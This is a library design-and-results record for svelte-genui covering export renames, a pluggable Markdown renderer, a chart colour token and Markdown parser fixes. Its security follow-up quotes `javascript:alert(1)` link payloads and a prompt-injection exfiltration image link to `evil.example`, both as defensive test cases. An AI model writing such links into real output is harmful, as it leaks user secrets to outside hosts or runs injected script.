# 002 — Real-World Integration Refinements (Exports, Markdown Plugability, Data Tokens & Parser)

**Status**: Completed, Verified & Pushed to GitHub (`2026-12-13`)

---

## 1. Decisions for the Implementer (TL;DR)

- **Eliminate Type/Component Export Shadowing**: Rename the 3 conflicting Svelte component exports in `packages/svelte/src/index.ts` from `TabsBlock`, `ChartBlock`, `CodeBlock` to `Tabs`, `Chart`, `Code` so `export * from '@svelte-genui/core'` exposes `TabsBlock`, `ChartBlock`, and `CodeBlock` types directly without collision.
- **Pluggable Markdown Renderer via Props + Context**: Add optional `renderMarkdown?: (src: string) => string` and `markdownComponent?: Component<{ content: string; class?: string }>` props to `GenUIRenderer` and `GenUIProvider`, propagated via Svelte context so nested `Callout` and `Tabs` automatically use the host's Markdown engine without overriding `Callout` or `Tabs`.
- **Separate Data Visualization Token (`--genui-data`) from UI Accent (`--genui-accent`)**: Add `--genui-data` and `--genui-data-soft` to all built-in theme presets (`neutral`, `parchment`, `glass-slate`, `shadcn-bridge`) and bind `ChartBlock` + untoned `MetricGrid` sparklines to `--genui-data` while buttons/tabs/callouts remain `--genui-accent`.
- **Fix Markdown Image & Balanced-Paren URL Parsing**: Match `![alt](url)` before `[label](url)` with balanced single-level parentheses `((?:[^()\s]|\([^()\s]*\))+)`, eliminating stray `)` on `[x](javascript:alert(1))` and stray `!` on `![alt](url)`, while protecting URLs in sentinel tokens against bold/italic `_` mangling.

---

## 2. Background

While integrating `https://github.com/asahfikir/svelte-genui` into a production light-theme Svelte dashboard, real-world DX and edge-case bugs surfaced around TypeScript type imports, custom Markdown rendering inside `Callout`/`Tabs`, shared accent vs chart color tokens, and inline Markdown regex handling of parentheses and image syntax.

---

## 3. Problem

1. Importing `type { ChartBlock }` from `'svelte-genui'` resolved to the `ChartBlock.svelte` component constructor instead of the `@svelte-genui/core` interface (`TabsBlock` and `CodeBlock` had the same collision).
2. Consumers with their own Markdown renderer (`marked` / custom citation links) could override `MarkdownBlock` nowhere cleanly—forcing them to override both `Callout` and `Tabs` via `extendRegistry`.
3. Interactive buttons/tabs (`--genui-accent`) shared the exact same token as default bar/line chart series, preventing cohesive secondary chart palettes out of the box.
4. `[^)\s]+` in inline link parsing stopped early at the first `)` in `javascript:alert(1)` (leaving a trailing `)`), and missing `![alt](url)` matching left a stray `!` before images or stripped unsafe image links.

---

## 4. Prior Art / Adjacent Mechanisms

- `packages/svelte/src/index.ts` — Already named 7 of 10 components without the `Block` suffix (`MetricGrid`, `DataTable`, `StatusList`, `Callout`, `Timeline`, `KeyValue`, `ActionBar`).
- `packages/svelte/src/components/GenUIProvider.svelte` & `GenUIRenderer.svelte` — Context propagation pattern via `setGenUIContext` / `getGenUIContext`.

---

## 5. Questions and Answers

1. **Rename components (`Tabs`, `Chart`, `Code`) or rename types?**
   - Rename the 3 component exports to `Tabs`, `Chart`, `Code` to match the other 7 components cleanly and keep `@svelte-genui/core`'s `*Block` type names consistent.
2. **How should `GenUIRenderer` propagate `renderMarkdown` / `markdownComponent` to `Callout` and `Tabs`?**
   - Merge over `getGenUIContext()` and call `setGenUIContext(...)` inside `GenUIRenderer` itself so `MarkdownBlock` reads the active renderer automatically at any nesting depth.

---

## 6. Design (Frozen)

- **`packages/core/src/markdown.ts`**: Balanced-paren URL pattern `((?:[^()\s]|\([^()\s]*\))+)`; handle `!\[...\]\(...\)` -> safe `<img>` (`http(s)`) or bare escaped `alt`; handle `\[...\]\(...\)` -> safe `<a>` (`http(s)`) or bare escaped `label`; protect emitted tags with sentinel tokens before `**`/`__`/`~~`/`*` passes; update `stripMarkdown()` to handle images before links cleanly.
- **`packages/svelte/src/context.ts`, `GenUIProvider.svelte`, `GenUIRenderer.svelte`, `MarkdownBlock.svelte`**: Export `GenUIMarkdownRenderer` and `GenUIMarkdownComponent`; pass and inherit via context.
- **`packages/svelte/src/themes/*.css`, `base.css`, `ChartBlock.svelte`, `MetricGrid.svelte`**: Define `--genui-data` & `--genui-data-soft` in every theme preset; use `--genui-data` for default chart series and untoned sparklines.
- **`packages/svelte/src/index.ts`**: Export `Tabs`, `Chart`, `Code` components cleanly alongside `@svelte-genui/core` types.

---

## 7. Implementation Plan

1. Update `packages/core/src/markdown.ts` and expand `packages/core/src/__tests__/core.test.ts`.
2. Update `packages/svelte` (`index.ts`, `context.ts`, `GenUIProvider.svelte`, `GenUIRenderer.svelte`, `MarkdownBlock.svelte`, `ChartBlock.svelte`, `MetricGrid.svelte`, `styles/base.css`, `themes/*.css`).
3. Add Data Color dial to `apps/playground/src/routes/+page.svelte` and update `README.md`.
4. Verify `svelte-genui` (`bun test`, `bun run check`, `bun run build:playground`) and `high-hrothgar` (`bun run check`, `bun test`), update Section 10, and push `origin main`.

---

## 8. Examples

- **✓** `import { Chart, type ChartBlock } from 'svelte-genui'` resolves cleanly to the Svelte component and TypeScript interface respectively.
- **✓** `<GenUIRenderer content={msg} renderMarkdown={customFn} />` applies `customFn` inside top-level prose, `Callout`, and `Tabs` panels automatically.
- **✓** `renderMarkdown('[x](javascript:alert(1))')` -> `'<p>x</p>'`; `renderMarkdown('![Alt](javascript:alert(1))')` -> `'<p>Alt</p>'`; `renderMarkdown('![Chart](https://example.com/a.png)')` -> clean `<img>` with no stray `!`.
- **❌** Do not allow `data:` or `javascript:` URLs in `![alt](url)` or `[label](url)`.

---

## 9. Trade-offs

- **Renaming `TabsBlock`/`ChartBlock`/`CodeBlock` exports to `Tabs`/`Chart`/`Code`**: Minor breaking change only for callers importing the 3 suffixed component symbols directly during initial `0.1.0` adoption, traded for clean consistency across all 10 component names and zero type shadowing.

---

## 10. Implementation Results

- **Fixes Implemented (`2026-12-13`)**:
  1. **Zero Type/Component Shadowing**: Renamed `TabsBlock`, `ChartBlock`, `CodeBlock` component exports in `packages/svelte/src/index.ts` to `Tabs`, `Chart`, `Code`, leaving `@svelte-genui/core`'s `TabsBlock`, `ChartBlock`, `CodeBlock` interfaces unshadowed.
  2. **Pluggable Markdown Renderer**: Added `renderMarkdown` (`GenUIMarkdownRenderer`) and `markdownComponent` (`GenUIMarkdownComponent`) to `GenUIContextValue`, `GenUIProvider.svelte`, `GenUIRenderer.svelte`, and `MarkdownBlock.svelte`, inherited automatically across nested `Callout` and `Tabs` blocks via Svelte context.
  3. **Separated Data Color Token**: Added `--genui-data` and `--genui-data-soft` to `neutral.css`, `parchment.css`, `glass-slate.css`, and `shadcn-bridge.css`, updated `ChartBlock.svelte` + `MetricGrid.svelte` + `base.css`, and added a live `Chart Data` color dial to `apps/playground`.
  4. **Fixed Markdown Parens & Images**: Added balanced single-level paren matching `((?:[^()\s]|\([^()\s]*\))+)`, handled `![alt](url)` before `[label](url)` without leaving stray `)` or `!`, and protected emitted `<img>`/`<a>` tags in sentinel tokens prior to bold/italic formatting.
- **Verification**:
  - `svelte-genui`: `bun test` (**8 pass, 0 fail**, 35 assertions), `bun run check` (**0 errors and 0 warnings**), `bun run build:playground` succeeded cleanly.
  - `high-hrothgar`: `bun run check` (**0 errors and 0 warnings**), `bun test` (**19 pass, 0 fail**, 145 assertions).


### Security & Nested-Placeholder Follow-Up (`allowImages` + Sentinel Order)
- **Trigger**: Security testing from Qiscus dashboard integration caught two remaining issues in `renderMarkdown`:
  1. External `![pixel](https://evil.example/p.png?stolen=secret)` rendered an `<img>` automatically, creating a prompt-injection data-exfiltration vector.
  2. Linked images `[![a](https://.../i.png)](https://...)` leaked `\uE000T0\uE001` inside `<a>` because links and images shared one `T` token namespace restored without outer-to-inner ordering.
- **Changes**:
  - `@svelte-genui/core` (`packages/core/src/markdown.ts`): Added `AllowImagesPolicy` (`boolean | string[] | ((url: string) => boolean)`) and `RenderMarkdownOptions` (`allowImages`, defaulting to `false` so unallowed external images render safely as alt text without network requests). Split sentinel namespaces into `L` (links), `I` (images), and `C` (code spans), restored strictly outer-to-inner (`L -> I -> C`) so `[![a](...)](...)` and `` [`code`](...) `` render cleanly without placeholder leaks.
  - `svelte-genui` (`context.ts`, `GenUIProvider.svelte`, `GenUIRenderer.svelte`, `MarkdownBlock.svelte`): Added `allowImages` prop/context propagation defaulting to `false`.
  - Updated `README.md` and `packages/core/src/__tests__/core.test.ts`.
- **Verification**:
  - `svelte-genui`: `bun test` (**8 pass, 0 fail**, 43 assertions), `bun run check` (**0 errors and 0 warnings**), `bun run build:playground` succeeded (`✓ built in 3.17s`).
  - `high-hrothgar`: `bun run check` (**0 errors and 0 warnings**), `bun test` (**19 pass, 0 fail**, 145 assertions).


### Fail-Closed Predicate & Host Query Warning (`2026-12-14`)
- **Commit**: `51721e4` on `origin/main` (`https://github.com/asahfikir/svelte-genui.git`).
- **Changes**:
  - Wrapped `policy(rawUrl)` inside `try { ... } catch { return false; }` in `packages/core/src/markdown.ts` so throwing `allowImages` callbacks degrade cleanly to alt text instead of crashing renders.
  - Added throwing-callback assertion in `packages/core/src/__tests__/core.test.ts`.
  - Documented in `README.md` that hosts on the `allowImages` allow-list still receive model-written query strings (list only self-controlled hosts or validate URLs with a predicate function).
- **Status**: Clean on `origin/main`; `bun test` (**8 pass, 0 fail**, 44 assertions), `bun run check` (**0 errors and 0 warnings**).
